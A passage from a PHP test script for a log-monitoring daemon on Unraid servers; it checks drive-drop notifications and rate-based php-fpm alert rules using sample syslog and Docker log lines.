t('D2w: the same drop still logging after the cooldown, the drive not back: none', count($calls()) === 0, json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));

/* four drives in one minute: Unraid's offline lines of the example host's sde to sdh */
$fresh();
$four = [];
foreach (['sde', 'sdf', 'sdg', 'sdh'] as $i => $dv) {
  $dd = lk_drive_scan("dev $dv")[0]['drive'];
  $four[] = "Dec 10 18:40:0$i srv emhttpd: offline: " . str_replace(' ', '_', $dd['model']) . '_' . $dd['serial'] . " ($dv) 512 7814037168";
}
lk_flush(hits_of($compiled, $four, time()), $cfg);
$c = $calls();
t('D3: four drives go away in one minute: four notifications, one per drive', count($c) === 4 && count(array_filter(['sde', 'sdf', 'sdg', 'sdh'], fn($dv) => count(array_filter($c, fn($x) => str_contains($subj($x), "$dv,"))) === 1)) === 4, json_encode(array_map($subj, $c), JSON_UNESCAPED_UNICODE));
$unk = [];
foreach (['sdq', 'sdr', 'sds', 'sdt'] as $i => $dv) $unk[] = "Dec 10 18:41:0$i srv emhttpd: offline: WDC_WD40EFRX-68N32N0_WD-WCC7K000000$i ($dv) 512 7814037168";
@unlink($argvlog);
lk_flush(hits_of($compiled, $unk, time()), $cfg);
$c = $calls();
t('D3: four drives the server no longer knows: four notifications, each by model and serial tail', count($c) === 4 && count(array_unique(array_map($subj, $c))) === 4 && !array_filter($c, fn($x) => !str_contains($subj($x), 'WDC WD40EFRX-68N32N0 (serial …000')) && !str_contains(json_encode($c), 'WCC7K000000'), json_encode(array_map($subj, $c), JSON_UNESCAPED_UNICODE));

$fresh();
lk_flush(hits_of($compiled, ['Dec 10 18:50:00 srv kernel: ata32: hard resetting link'], time()), $cfg);
t('D4: control: that line is a warning of another rule on a drive', ($w = lk_match($compiled, 'Dec 10 18:50:00 srv kernel: ata32: hard resetting link', 'syslog')) && $w[0]['id'] === 'ata-link-slow' && $w[0]['severity'] === 'warning');
t('D4: a warning of another rule at the default level: none', count($calls()) === 0);
$sdk = ["Dec 10 18:51:00 srv kernel: ata32.00: model number mismatch 'WDC' != 'ASMT109x- Config'", 'Dec 10 18:51:00 srv kernel: ata32: hard resetting link', 'Dec 10 18:51:01 srv kernel: ata32.00: detaching (SCSI 31:0:0:0)'];
lk_flush(hits_of($compiled, $sdk, time()), $cfg);
$c = $calls();
t('D4: a drop with another rule\'s warning on that drive: one notification, of the drop only', count($c) === 1 && str_contains($subj($c[0]), 'sdk') && !str_contains($body($c[0]), 'hard resetting'), json_encode($c, JSON_UNESCAPED_UNICODE));
t('D4: the "SCSI h:c:t:l" in a drop line (here naming sdj) does not tie that other drive to the port', !isset(lk_drops()[lk_drop_key($full)]), json_encode(lk_drops(), JSON_UNESCAPED_UNICODE));

@unlink($argvlog);
lk_flush(hits_of($compiled, $drop, time()), $cfg);
t('D5: control: the drop of sdj notifies once', count($calls()) === 1);
@unlink($argvlog);
$drops = array_map(fn($l) => str_replace('Dec 10 18:20', 'Dec 10 19:00', $l), $drop);
$sys = "$fx/sys/block";
rename("$sys/sdj", "$root/sdj.away"); DriveMap::shared()->refresh(); lk_drops_back();
$dj = lk_drops()[lk_drop_key($full)] ?? [];
t('D5: the dropped drive missing from the server is marked gone, not back', !empty($dj['gone']) && empty($dj['back']), json_encode($dj, JSON_UNESCAPED_UNICODE));
t('M14b: Unraid\'s offline line of a drive the server no longer knows is named as Lookout knew it', ($ld = lk_drives($drop[4])) && $ld[0]['label'] === $dj['label'] && str_contains($ld[0]['label'], 'ST4000VN006') && str_contains($ld[0]['label'], '…4D27') && !str_contains($ld[0]['label'], $full), json_encode($ld, JSON_UNESCAPED_UNICODE));
lk_flush(hits_of($compiled, $drops, time()), $cfg);
t('D5: more lines while it is still gone, the server no longer knowing it on its port: none', count($calls()) === 0, json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));
lk_flush(hits_of($compiled, ['Dec 10 19:01:00 srv kernel: ata90.00: detaching (SCSI 89:0:0:0)'], time()), $cfg);
t('D5: a drop on another port the server does not know: its own notification', count($calls()) === 1 && str_contains($subj($calls()[0]), 'on ata90'), json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));
@unlink($argvlog);
rename("$root/sdj.away", "$sys/sdj"); DriveMap::shared()->refresh(); lk_drops_back();
t('D5: back on the server: marked back', !empty(lk_drops()[lk_drop_key($full)]['back']));
lk_flush(hits_of($compiled, array_map(fn($l) => str_replace('Dec 10 18:20', 'Dec 10 19:10', $l), $drop), time()), $cfg);
t('D5: it goes away again: one new notification', count($calls()) === 1, json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));
@unlink($argvlog);
file_put_contents($bootFile, "boot-2\n"); DriveMap::shared()->refresh(); lk_drops_back();
t('D5: after a reboot with the drive on the server: back', !empty(lk_drops()[lk_drop_key($full)]['back']));
file_put_contents($bootFile, "boot-1\n");

$fresh();
lk_flush(hits_of($compiled, $drop, time()), lk_clean_config(['muted' => ['ata-model-mismatch', 'ata-revalidation-failed', 'ata-device-disabled', 'ata-device-detached', 'emhttpd-device-offline']]));
t('D6: the drop rules muted: none', count($calls()) === 0);
$fresh();
lk_flush(hits_of($compiled, $drop, time()), lk_clean_config(['notify' => 'off']));
t('D6: notifications Off: none', count($calls()) === 0);
$fresh();
lk_flush(hits_of($compiled, $drop, time()), lk_clean_config(['notify' => 'warning']));
t('D6: at Warning and critical findings: also exactly one', count($calls()) === 1, (string)count($calls()));
$fresh();
lk_flush(hits_of($compiled, $drop, time()), $cfg);
@unlink($argvlog);
lk_flush(hits_of($compiled, ['Dec 10 19:20:00 srv kernel: ata31.00: error: { UNC }', 'Dec 10 19:20:01 srv kernel: ata31.00: detaching (SCSI 30:0:0:0)'], time()), $cfg);
$c = $calls();
t('D4b: a critical error on a drive whose drop was notified: its own mail, without the drop\'s line', count($c) === 1 && str_contains($body($c[0]), '{ UNC }') && !str_contains($body($c[0]), 'detaching'), json_encode($c, JSON_UNESCAPED_UNICODE));
/* the notification cannot be sent: the drop is not remembered as notified, its next line tries again */
$fresh();
$failing = "$root/notify-fails"; file_put_contents($failing, "#!/bin/bash\nexit 1\n"); chmod($failing, 0755);
putenv("LK_NOTIFY=$failing");
lk_flush(hits_of($compiled, $drop, time()), $cfg);
putenv("LK_NOTIFY=$stub");
t('D8: a send that failed is not remembered as done', !isset(lk_drops()[lk_drop_key($full)]['at']), json_encode(lk_drops(), JSON_UNESCAPED_UNICODE));
lk_flush(hits_of($compiled, ['Dec 10 18:20:45 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168'], time()), $cfg);
t('D8: the next line of that drop sends it', count($calls()) === 1, json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));
/* the flash drive cannot be written: still one notification per drop while the daemon runs, and the log says why */
$fresh(); @mkdir("$root/var/log", 0755, true); @unlink("$root/var/log/lookout.log");
chmod($flashDir, 0555);
lk_flush(hits_of($compiled, $drop, time()), $cfg);
lk_flush(hits_of($compiled, ['Dec 10 18:20:46 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168'], time()), $cfg);
chmod($flashDir, 0755);
t('D9: drops.json not writable: one notification, not one per line', count($calls()) === 1 && !is_file("$flashDir/drops.json"), (string)count($calls()));
t('D9: and the log says so', str_contains((string)@file_get_contents("$root/var/log/lookout.log"), 'cannot write drops.json'));
$r = lk_check_rule(['id' => 'x', 'pattern' => 'a', 'always_notify' => 'yes'], 0);
t('D7: always_notify must be true or false', ($r['_invalid'] ?? '') === 'always_notify must be true or false' && !isset(lk_check_rule(['id' => 'x', 'pattern' => 'a', 'always_notify' => true], 0)['_invalid']));
$shipped = array_column(array_filter(lk_load_rules(), fn($x) => ($x['always_notify'] ?? false) === true), 'id');
sort($shipped);
t('D7: the shipped always_notify rules are the five drive-drop rules', $shipped === ['ata-device-detached', 'ata-device-disabled', 'ata-model-mismatch', 'ata-revalidation-failed', 'emhttpd-device-offline'], json_encode($shipped));

// ---- 2026.12.16b: a rule with "rate" (webgui-stalled): a pile of lines is one finding, one line is none ----
/* example data in the format of a server whose web GUI stalled: php-fpm's workers killed by SIGKILL every half minute,
 * containerd's calls timing out in Docker's own log. A real 12-13 log of a forum server gave 687 such php-fpm lines in
 * 3 hours and no finding (REGISTER F93). */
$rate_now = (int)strtotime('2026-12-11 12:00:00');
$fpm = fn(int $t) => date('M j H:i:s', $t) . ' srv php-fpm[4321]: [WARNING] [pool www] child ' . (50000 + $t % 1000) . ' exited on signal 9 (SIGKILL) after 12.5 seconds from start';
$ctd = fn(int $t) => 'time="' . gmdate('Y-m-d\TH:i:s', $t) . '.123456789Z" level=error msg="post event" error="context deadline exceeded"';
/* the daemon's loop: lk_line_hits (old code: lk_match, which knows no rate), pending by rule and signature, read when logged */
function rate_hits(array $compiled, array $lines): array {
  $p = [];
  foreach ($lines as [$l, $src, $t]) foreach ((function_exists('lk_line_hits') ? lk_line_hits($compiled, $l, $src, $t) : lk_match($compiled, $l, $src)) as $r) {
    $k = $r['id'] . ':' . lk_signature($l);
    if (isset($p[$k])) { $p[$k][4]++; $p[$k][5] = $l; $p[$k][6] = $t; } else $p[$k] = [$r, $l, $src, $t, 1, $l, $t];
  }
  return array_values($p);
}
$rr = array_values(array_filter(lk_load_rules(), fn($x) => $x['id'] === 'webgui-stalled'))[0] ?? [];
t('R0: the shipped rule webgui-stalled: critical, syslog and docker, 10 lines in 600 s', ($rr['rate'] ?? null) === ['count' => 10, 'seconds' => 600, 'gap' => 1800] && ($rr['severity'] ?? '') === 'critical' && ($rr['log_sources'] ?? []) === ['syslog', 'docker'], json_encode($rr['rate'] ?? null));
if (function_exists('lk_rate')) lk_rate(['id' => 'x'], 0, true);
$t0 = $rate_now - 3 * 3600;
$nine = array_map(fn($i) => [$fpm($t0 + 30 * $i), 'syslog', $t0 + 30 * $i], range(0, 8));
t('R1: control: one php-fpm SIGKILL line matches the pattern', count(lk_match($compiled, $nine[0][0], 'syslog')) === 1);
t('R1: nine lines in 4 minutes: no hit', rate_hits($compiled, $nine) === []);
$burst = array_map(fn($i) => [$fpm($t0 + 270 + 30 * $i), 'syslog', $t0 + 270 + 30 * $i], range(0, 40));   // 20 more minutes
$burst = array_merge($burst, array_map(fn($i) => [$ctd($t0 + 600 + 20 * $i), 'docker', $t0 + 600 + 20 * $i], range(0, 5)));
$h = rate_hits($compiled, $burst);
$first = array_values(array_filter($h, fn($x) => isset($x[0]['_since'])))[0] ?? null;
t('R2: the tenth line within 10 minutes is a hit that starts at the first line, holding the nine before it', $first !== null && $first[0]['_since'] === $t0 && $first[0]['_held'] === 9, json_encode($first[0] ?? null));
[$d] = lk_merge_hits(['findings' => []], $h, 300, 500);
$fs = array_values(array_filter($d['findings'], fn($f) => $f['rule_id'] === 'webgui-stalled'));
t('R2: the burst from both logs is one finding, from its first line to its last, every line counted', count($fs) === 1 && $fs[0]['timestamp'] === gmdate('c', $t0) && $fs[0]['last_seen'] === gmdate('c', $t0 + 1470) && $fs[0]['repeat_count'] === 9 + 41 + 6,
  json_encode(array_map(fn($f) => [$f['timestamp'], $f['last_seen'], $f['repeat_count'], $f['log_source']], $fs)));
$later = rate_hits($compiled, [[$fpm($t0 + 2400), 'syslog', $t0 + 2400]]);
[$d] = lk_merge_hits($d, $later, 300, 500);
$fs = array_values(array_filter($d['findings'], fn($f) => $f['rule_id'] === 'webgui-stalled'));
t('R3: a line 15 minutes after the last one is still the burst: the same finding, later end', count($later) === 1 && count($fs) === 1 && $fs[0]['last_seen'] === gmdate('c', $t0 + 2400), count($later) . ' ' . json_encode(array_column($fs, 'last_seen')));
t('R4: a line an hour after the burst ended starts nothing on its own', rate_hits($compiled, [[$fpm($t0 + 6000), 'syslog', $t0 + 6000]]) === []);
// a burst read late (a backlog at the first start of a boot, a previous boot's log): the finding ends at its last line,
// not when it was read, and a burst after it is judged against that end
$late = array_map(fn($x) => [$x[0], $x[1], $x[2], $t0 + 9000, $x[4], $x[5], $t0 + 9000] + array_slice($x, 7, null, true), $h);
[$dl] = lk_merge_hits(['findings' => []], $late, 300, 500);
$fl = array_values(array_filter($dl['findings'], fn($f) => $f['rule_id'] === 'webgui-stalled'));
t('R8: a burst read 2.5 hours late: its finding still ends at its last line', count($fl) === 1 && $fl[0]['last_seen'] === gmdate('c', $t0 + 1470), json_encode(array_column($fl, 'last_seen')));
if (function_exists('lk_rate')) lk_rate(['id' => 'x'], 0, true);
$sparse = array_map(fn($i) => [$fpm($t0 + 120 * $i), 'syslog', $t0 + 120 * $i], range(0, 59));
t('R5: one line every 2 minutes for 2 hours (5 in 10 minutes): no hit', rate_hits($compiled, $sparse) === []);
if (function_exists('lk_rate')) lk_rate(['id' => 'x'], 0, true);
$g = lk_notify_groups($h, new_rules($h)); $g = reset($g);
$m = $g ? lk_notify_message($g['hits'], $g['drive']) : ['description' => '(no hits, so no notification)', 'message' => ''];
t('R6: the mail gives the span and the line count, and points at memory', str_contains($m['description'], date('M j H:i:s', $t0) . ' to ') && str_contains($m['description'], '(56 lines)') && str_contains($m['message'], '/proc/pressure/memory'), $m['description']);
foreach ([[['count' => 1, 'seconds' => 600], false], [['count' => 10, 'seconds' => 600, 'gap' => 60], false], [['count' => 10, 'seconds' => 5], false], [['count' => '10', 'seconds' => 600], false],
          [['count' => 10, 'seconds' => 600, 'every' => 1], false], ['often', false], [['count' => 10, 'seconds' => 600], true], [['count' => 10, 'seconds' => 600, 'gap' => 1800], true]] as [$q, $ok]) {
  $r = lk_check_rule(['id' => 'x', 'pattern' => 'a', 'rate' => $q], 0);
  t('R7: rate ' . json_encode($q) . ($ok ? ' is accepted' : ' is refused, with the reason'), $ok ? !isset($r['_invalid']) : str_starts_with((string)($r['_invalid'] ?? ''), 'rate must be'), json_encode($r['_invalid'] ?? null));
}
// ---- 2026.12.21a: php-fpm "server reached max_children": one line is info, three within 10 minutes a warning ----
/* php-fpm logs one such line per episode (measured: 1 line for 7 hard refreshes at the limit), so lines are episodes */
$mc = fn(int $t) => date('M j H:i:s', $t) . ' srv php-fpm[4321]: [WARNING] [pool www] server reached max_children setting (50), consider raising it';
$byid = array_column(lk_load_rules(), null, 'id');
t('W0: the shipped rules: php-fpm-max-children is info without rate, php-fpm-max-children-repeated a warning at 3 lines in 600 s',
  ($byid['php-fpm-max-children']['severity'] ?? '') === 'info' && !isset($byid['php-fpm-max-children']['rate'])
  && ($byid['php-fpm-max-children-repeated']['severity'] ?? '') === 'warning' && ($byid['php-fpm-max-children-repeated']['rate'] ?? null) === ['count' => 3, 'seconds' => 600, 'gap' => 600],
  json_encode([$byid['php-fpm-max-children']['severity'] ?? null, $byid['php-fpm-max-children-repeated']['rate'] ?? null]));
t('W0: the text no longer calls the limit hardcoded and names the file', !str_contains(json_encode($byid['php-fpm-max-children']), 'hardcoded') && $byid['php-fpm-max-children']['config_file'] === '/etc/php-fpm.d/www.conf' && $byid['php-fpm-max-children']['setting_path'] === '');
$ids = fn(array $h) => array_map(fn($x) => $x[0]['id'], $h);
lk_rate(['id' => 'x'], 0, true);
$m0 = $rate_now - 5 * 3600;
$h1 = rate_hits($compiled, [[$mc($m0), 'syslog', $m0]]);
t('W1: one line: the info rule only', $ids($h1) === ['php-fpm-max-children'], json_encode($ids($h1)));
$h2 = rate_hits($compiled, [[$mc($m0 + 200), 'syslog', $m0 + 200]]);
t('W2: a second line 200 s later: still the info rule only', $ids($h2) === ['php-fpm-max-children'], json_encode($ids($h2)));
$h3 = rate_hits($compiled, [[$mc($m0 + 590), 'syslog', $m0 + 590]]);
$w = array_values(array_filter($h3, fn($x) => $x[0]['id'] === 'php-fpm-max-children-repeated'))[0] ?? null;
t('W3: the third line within 600 s: the warning too, from the first line on, holding the two before it', $w !== null && $w[0]['_since'] === $m0 && $w[0]['_held'] === 2 && count($h3) === 2, json_encode($ids($h3)));
[$dm] = lk_merge_hits(['findings' => []], array_merge($h1, $h2, $h3), 300, 500);
$fi = array_values(array_filter($dm['findings'], fn($f) => $f['rule_id'] === 'php-fpm-max-children'));
$fw = array_values(array_filter($dm['findings'], fn($f) => $f['rule_id'] === 'php-fpm-max-children-repeated'));
t('W4: the three lines are counted as info (per 300 s window), and are one warning from the first line to the last', array_sum(array_column($fi, 'repeat_count')) === 3 && array_unique(array_column($fi, 'severity')) === ['info']
  && count($fw) === 1 && $fw[0]['severity'] === 'warning' && $fw[0]['repeat_count'] === 3 && $fw[0]['timestamp'] === gmdate('c', $m0) && $fw[0]['last_seen'] === gmdate('c', $m0 + 590),
  json_encode(array_map(fn($f) => [$f['rule_id'], $f['severity'], $f['repeat_count'], $f['timestamp'], $f['last_seen']], $dm['findings'])));
lk_rate(['id' => 'x'], 0, true);
$spread = array_map(fn($i) => [$mc($m0 + 400 * $i), 'syslog', $m0 + 400 * $i], range(0, 9));
$hs = rate_hits($compiled, $spread);
t('W5: ten lines 400 s apart (2 in any 600 s): no warning, info only', array_values(array_unique($ids($hs))) === ['php-fpm-max-children'], json_encode(array_values(array_unique($ids($hs)))));
lk_rate(['id' => 'x'], 0, true);
$edge = array_map(fn($i) => [$mc($m0 + 300 * $i), 'syslog', $m0 + 300 * $i], range(0, 2));
t('W6: three lines exactly 600 s from first to last: a warning', in_array('php-fpm-max-children-repeated', $ids(rate_hits($compiled, $edge)), true));
lk_rate(['id' => 'x'], 0, true);
$edge = array_map(fn($i) => [$mc($m0 + 301 * $i), 'syslog', $m0 + 301 * $i], range(0, 2));
t('W6: three lines 602 s from first to last: none', !in_array('php-fpm-max-children-repeated', $ids(rate_hits($compiled, $edge)), true));
lk_rate(['id' => 'x'], 0, true);
exit($fail);
